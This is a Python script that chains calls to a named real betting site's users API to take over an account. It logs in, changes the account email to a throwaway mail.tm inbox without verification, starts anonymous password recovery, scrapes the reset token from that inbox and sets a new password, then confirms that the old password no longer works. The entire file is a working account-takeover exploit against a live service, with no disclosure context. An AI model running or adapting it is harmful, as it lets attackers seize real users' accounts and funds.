#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""premierbet users-api ATO chain: session -> email swap -> anonymous recovery -> password reset -> login."""
import json, sys, time, uuid, re, requests

BASE = "https://users-api.premierbet.com"
Q = "?country=TG&locale=fr&group=g8&platform=desktop"   # 换国家/租户改这里
NS = uuid.UUID("1b671a64-40d5-491e-99b0-da01ff1f3341")

def tri():
    c = str(uuid.uuid4())
    return {"X-CLIENT-TOKEN": c,
            "X-XSRF-TOKEN-users": str(uuid.uuid5(NS, c)),
            "X-SAH-DEVICE": str(uuid.uuid4()),
            "Content-Type": "application/json",
            "Origin": "https://www.premierbet.com",
            "Accept": "application/json, text/plain, */*",
            "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0 Safari/537.36"}

def login(sess, login_id, password):
    return sess.post(BASE + "/tg/v3/auth/login" + Q, headers=tri(),
                     data=json.dumps({"login": login_id, "password": password}), timeout=30)

def mailtm_new():
    dom = requests.get("https://api.mail.tm/domains", timeout=30).json()["hydra:member"][0]["domain"]
    addr = "artex42%s@%s" % (uuid.uuid4().hex[:10], dom); pw = "Arx!" + uuid.uuid4().hex[:12]
    requests.post("https://api.mail.tm/accounts", json={"address": addr, "password": pw}, timeout=30).raise_for_status()
    tok = requests.post("https://api.mail.tm/token", json={"address": addr, "password": pw}, timeout=30).json()["token"]
    return addr, tok

def mailtm_wait(tok, want=40):
    h = {"Authorization": "Bearer " + tok}
    for _ in range(want):
        for m in requests.get("https://api.mail.tm/messages", headers=h, timeout=30).json().get("hydra:member", []):
            d = requests.get("https://api.mail.tm/messages/" + m["id"], headers=h, timeout=30).json()
            htm = d.get("html") or ""
            if isinstance(htm, list):
                htm = "\n".join(map(str, htm))
            body = (d.get("text") or "") + "\n" + htm
            mm = re.search(r"token=([0-9A-Fa-f]{16,64})", body)
            if mm:
                return mm.group(1)
        time.sleep(2)
    return None

def main():
    acct, pw = sys.argv[1], sys.argv[2]
    s = requests.Session()
    r = login(s, acct, pw)
    print("[login]", r.status_code)
    assert r.status_code == 200
    email, mtok = mailtm_new()
    r = s.patch(BASE + "/tg/v3/users/me" + Q, headers=tri(), data=json.dumps({"email": email}), timeout=30)
    print("[PATCH email]", email, r.status_code); assert r.status_code == 204
    print("[GET me]", s.get(BASE + "/tg/v3/users/me" + Q, headers=tri(), timeout=30).text[:200])
    s2 = requests.Session()
    r = s2.post(BASE + "/tg/v3/users/password-recovery/email:init" + Q, headers=tri(),
                data=json.dumps({"email": email}), timeout=30)
    print("[anon init]", r.status_code); assert r.status_code == 204
    token = mailtm_wait(mtok); print("[token]", token); assert token
    newpw = "Zq7!" + uuid.uuid4().hex[:10]
    r = s2.post(BASE + "/tg/v3/users/password-recovery/email:confirm" + Q, headers=tri(),
                data=json.dumps({"email": email, "token": token, "password": newpw, "confirmPassword": newpw}), timeout=30)
    print("[anon confirm]", r.status_code); assert r.status_code == 204
    print("[login newpw]", login(requests.Session(), acct, newpw).status_code)
    print("[login oldpw]", login(requests.Session(), acct, pw).status_code)

if __name__ == "__main__":
    main()